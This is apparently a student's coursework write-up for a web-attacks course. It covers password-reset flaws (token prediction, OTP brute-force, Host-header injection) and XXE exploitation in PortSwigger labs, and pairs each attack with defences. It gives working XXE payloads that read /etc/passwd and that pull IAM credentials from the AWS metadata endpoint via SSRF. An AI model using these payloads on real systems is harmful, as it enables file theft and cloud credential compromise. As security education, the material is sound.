# SWS304 – Advanced Web Attacks & Exploitations

##  Question 1: Password Reset Vulnerabilities — Token Analysis, Brute-Force & Host Header Injection [5 Marks]


## Part A — Theory & Code Review

### (i) Email-Token Password Reset Flow

At a high level, the email-token reset flow works in five stages. The user starts by entering their email into a "Forgot Password" form, which sends a POST request to the server asking to initiate a reset. The server then generates a token — ideally something random and unpredictable — and links it to that user's account. Next, the token gets stored in the database, usually with a timestamp so it can expire later. The server then emails the user a link that contains the token as a URL parameter. Finally, when the user clicks the link, the server checks whether the token is valid, hasn't expired, and hasn't been used before — and only then lets them set a new password.

Two properties the stored token absolutely needs to have:

- **Unpredictability / sufficient entropy:** The token has to come from a proper CSPRNG — something like `secrets.token_urlsafe()` in Python — with at least 128 bits of entropy. If it's predictable in any way, an attacker can just guess it offline without ever touching the server.
- **Hashed storage:** The server should only ever store a SHA-256 hash of the token, never the raw value. That way, even if someone dumps the database, they still can't use what they find to reset anyone's account.


### (ii) Vulnerability Analysis of the Vulnerable Flask Snippet

![alt text](screenshots/Q1fig1.png)

Looking at this code, there are four clear problems:

| # | Vulnerability Class | Responsible Line(s) | Why It's Exploitable |
|---|--------------------|--------------------|-----------------|
| 1 | Weak/Predictable Token (CWE-340) | `hashlib.md5((email + str(int(time.time()))).encode())` | MD5 is not a CSPRNG at all — the only inputs are the user's email (which the attacker knows) and the current Unix timestamp rounded to the nearest second. An attacker can just try every MD5 hash for a small time window and find the token. |
| 2 | No Token Expiry (CWE-613) | `db.save_token(user.id, token, expires=None)` | `expires=None` means the token literally never expires. If it ever leaks — through logs, email forwarding, anything — it works forever. |
| 3 | Host Header Injection (CWE-20) | `link = f"http://{request.host}/reset?token={token}"` | The reset link is built using `request.host`, which the attacker controls by simply changing the Host header in their request. The server will then email the victim a link pointing to the attacker's server. |
| 4 | User Enumeration (CWE-204) | `if not user: return "No such user", 404` | Returning a different status code for unknown emails makes it trivial to check whether any given email is registered — just watch for 404 vs 200. |

## Part B — Practical Exploitation

### (i) Reproducing the Vulnerable Endpoint

I deployed the vulnerable Flask snippet on my Kali Linux VM. I added a basic SQLite setup to simulate the database calls and replaced `send_email()` with a `print()` so the reset link just shows up in the terminal — no actual email server needed. The app ran fine at `http://127.0.0.1:5000`.

![alt text](screenshots/bruteforce.png)

### (ii) Brute-Forcing the 6-Digit OTP Endpoint

I modified the endpoint to generate a 6-digit OTP instead of an MD5 token, and made sure the `/verify-otp` endpoint had absolutely no rate limiting. Then I wrote the following script to brute-force it:


![alt text](screenshots/Q1-Fig2.png)

![alt text](screenshots/bruteforce-running1.png)

The reason this works so quickly is that there are only one million possible OTPs (000000–999999), and with no rate limiting in place, the server will just keep answering requests. Even if the OTP was only valid for 10 minutes, that's still more than enough time to get through most of the keyspace.

![alt text](screenshots/bruteforce-success.png)


### (iii) Host Header Injection via Burp Suite

For this part, I intercepted a real POST request to `/forgot` using Burp Suite's proxy. The original request had `Host: 127.0.0.1:5000` as you'd expect. I then sent it to Repeater and swapped the Host header with my webhook.site URL.

![alt text](screenshots/Q1-brupsuit.jpg)

What makes this attack interesting is that the token itself doesn't need to be weak for this to work. The server generates a perfectly valid token, but then builds the reset link using whatever `request.host` says — which the attacker controls. So when the victim gets the email and clicks the link, their browser sends the token straight to the attacker's server. The cryptographic strength of the token is completely irrelevant here because the attack is against the delivery mechanism, not the token itself.


## Part C — Secure Re-implementation

### (i) Hardened Token Generation Code

Here's a rewritten version of the `/forgot` endpoint that fixes all four vulnerabilities identified above:

![alt text](screenshots/clean_code.png)

### (ii) Three Operational Defences method

**Defence Method 1 — Rate Limiting on the Reset Endpoint**

The server should cap password reset requests to something like 3–5 per email per hour, enforced at the nginx or WAF level. Without this, an attacker can hammer the endpoint fast enough to generate dozens of predictable MD5 tokens within the same second — making the timing attack from Part A trivially easy. Rate limiting removes that window entirely.

**Defence Method 2 — Centralised Audit Logging and Alerting**

Every reset attempt — whether it succeeds or fails — should be logged with the IP address, email, timestamp, and User-Agent. Feeding these into a SIEM like Splunk lets you set up alerts for things like one IP trying resets on 20 different accounts in 5 minutes, which would be completely invisible without logging. It turns a silent attack into something the security team can actually catch and respond to.

**Defence Method 3 — Reverse Proxy Host Header Stripping**

The Host Header Injection from Part B works because the application blindly trusts `request.host`. The fix at the infrastructure level is to configure the reverse proxy (nginx, Apache, AWS ALB) to always overwrite the Host header with the known correct hostname before the request reaches the app. That way it doesn't matter what the attacker puts in the Host field — the application never sees it.

# Question 2: XML External Entity (XXE) Attacks — File Read, SSRF & Defence [5 Marks]

## Part A — Theory & Parser Analysis

### (i) XML, DTDs and External Entities

**XML** (Extensible Markup Language) is basically a way to structure data using tags, similar to HTML but meant for data rather than presentation. It's used everywhere — SOAP web services, config files, office document formats like DOCX, and plenty of legacy enterprise APIs.

**A DTD** (Document Type Definition) is an optional block you can include in an XML document using a `<!DOCTYPE>` declaration. It defines what elements and attributes are valid in the document. It can also define "entities," which are basically shortcuts — you define a name and it gets replaced with something else when the document is parsed.

**An external entity** is where things get dangerous. Instead of just substituting a bit of text, an external entity tells the parser to go fetch content from a URI — either a file path like `file:///etc/passwd` or a remote URL like `http://internal-server/`. The parser fetches whatever is at that URI and drops the contents into the document.

The XXE vulnerability happens when you combine (a) a parser that actually does this by default and (b) user-supplied XML. An attacker can craft a document with a malicious DTD that defines an entity pointing at something sensitive — like the server's password file or an internal API endpoint. The parser helpfully fetches it and, if the application reflects any part of the parsed XML back in the response, the attacker gets to read it.

### (ii) Identifying the Vulnerable Parser Snippet

```python
# Snippet A — Not SAFE
from lxml import etree
parser = etree.XMLParser()   
doc = etree.fromstring(user_xml, parser)

# Snippet B — SAFE
import defusedxml.ElementTree as ET
doc = ET.fromstring(user_xml)  
```

**Snippet A is the vulnerable one.** The problem is `etree.XMLParser()` being called with no arguments — lxml's defaults leave external entity resolution and DTD loading enabled. An attacker just needs to include a `<!DOCTYPE>` block in their XML and the parser will process it without complaint.

**Snippet B is safe.** `defusedxml` is a library specifically designed to prevent these attacks. It disables DTDs and external entity resolution out of the box, and throws a proper exception (`DTDForbidden`, `EntitiesForbidden`) if anyone tries to use them. It's essentially a drop-in replacement for the standard library's `xml.etree.ElementTree`.


## Part B — Practical Exploitation: PortSwigger Labs

### Lab 1: Exploiting XXE to Retrieve Files

*Lab URL: https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files*

#### Step 1 — Find the XML Input

The lab is a shopping site. I browsed to a product page and clicked "Check stock" while Burp Suite was running in the background. Checking the proxy history, I could see the button sends a POST to `/product/stock` with `Content-Type: application/xml`. The body was a simple XML structure with a product ID and store ID — that's the injection point.

![alt text](screenshots/XMl_request.jpg)



#### Step 2 — Inject the Payload

I sent the request to Repeater and replaced the body with the following XXE payload. The idea is to define an entity called `xxe` that points at `/etc/passwd`, then reference it inside `<productId>` so the server reads the file and includes it in the error message:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

![alt text](screenshots/XXE_payload.jpg)


#### Step 3 — Confirm the Result

The server came back with HTTP 400 and `"Invalid product ID: root:x:0:0:root:/root:/bin/bash..."` — the entire contents of `/etc/passwd` dumped right in the error message. Lab marked as solved.

![alt text](screenshots/lab1_solved.jpg)


#### Lab 1 Summary

This lab shows the most straightforward XXE attack — read a local file and get it back in the response. It worked because the server's XML parser had DTD processing and external entity resolution switched on, and the application was kind enough to reflect the parsed `productId` value in the error message. The fix is simple in principle: disable external entities in the parser. But without that change, a single crafted request is enough to read any file the web server process has access to.


### Lab 2: Exploiting XXE to Perform SSRF

*Lab URL: https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf*

#### Step 1 — Confirm SSRF is Possible

Same endpoint as Lab 1. This time instead of reading a local file, the goal is to make the server send HTTP requests to internal infrastructure on my behalf — specifically the AWS EC2 metadata service at `169.254.169.254`, which is only reachable from inside the cloud instance itself. I started with a simple probe:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

The server returned `"Invalid product ID: meta-data"` — confirming it successfully reached the metadata endpoint and got a response.

![alt text](screenshots/SSRF.jpg)


#### Step 2 — Work Through the Metadata Tree

From here it's just a matter of following the directory structure the metadata service returns. Each response tells you what the next path segment is:

```
/latest                                                    → meta-data
/latest/meta-data/                                         → iam, hostname, instance-id...
/latest/meta-data/iam/                                     → security-credentials/
/latest/meta-data/iam/security-credentials/                → admin
/latest/meta-data/iam/security-credentials/admin           → full JSON credentials
```

![alt text](screenshots/path_dis.jpg)



#### Step 3 — Extract the Credentials

Final payload targeting the admin role directly:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```
![alt text](screenshots/Admin_role.jpg)

![alt text](screenshots/Token.png)

The response came back with a full JSON object containing `AccessKeyId`, `SecretAccessKey`, and a session `Token` — everything needed to authenticate to AWS as this role.


![alt text](screenshots/lab2_sloved.jpg)



#### Lab 2 Summary

This lab shows why XXE in cloud environments is so much more dangerous than just reading local files. The parser vulnerability is identical to Lab 1, but the impact is completely different. Because the server runs on AWS EC2, the metadata service is accessible from inside the instance — meaning the XML parser can reach it even though an outside attacker cannot. By working through the metadata API paths step by step, I pulled out real AWS credentials in about five requests. Those credentials could then be used to access other AWS services, exfiltrate data from S3, or create backdoor IAM users — all well beyond what the web application was ever supposed to allow.

## Part C — Defence Implementation

**Defence mwthod 1 — Disable DTD and External Entity Processing (Most Important)**

This is the fix that actually matters. Both labs work because the XML parser processes `<!DOCTYPE>` blocks and external entity references by default. Turning those off makes XXE impossible regardless of what the attacker sends:

```python

from lxml import etree
parser = etree.XMLParser(
    resolve_entities=False,   
    no_network=True,          
    load_dtd=False,           
    forbid_dtd=True           
)

import defusedxml.ElementTree as ET
doc = ET.fromstring(user_xml)

# Java — JAXP
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
```

**Defence method 2 — Validate Against a Strict Schema**

If the application only ever expects a simple `<stockCheck>` with two integer fields, enforce that with an XSD schema. Any document that contains a `<!DOCTYPE>` declaration or unexpected elements gets rejected before it even reaches the parser. Even better — if XML isn't actually required, switch to JSON. It has no concept of entities, so the attack surface disappears completely.

**Defence method 3 — Lock Down the Network and Enforce IMDSv2**

For the SSRF side demonstrated in Lab 2, the most effective infrastructure fix is enforcing AWS IMDSv2 on EC2 instances. IMDSv2 requires a session token that needs a separate PUT request to obtain — something an XXE payload simply cannot do. On top of that, egress firewall rules should block the web process from connecting to `169.254.0.0/16` and RFC 1918 private address ranges unless there's a specific documented reason. IAM roles should also follow least-privilege — so even if credentials get stolen, the attacker can't do much with them.

**Defence method 4 — WAF Rules for Early Detection**

A WAF rule flagging requests that contain `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, or `PUBLIC` in XML bodies won't stop every bypass technique, but it catches the vast majority of automated scanners and straightforward attacks. More importantly, even when it doesn't block an attack outright, it creates a log entry that the security team can investigate. Detection still has value even when prevention isn't perfect.

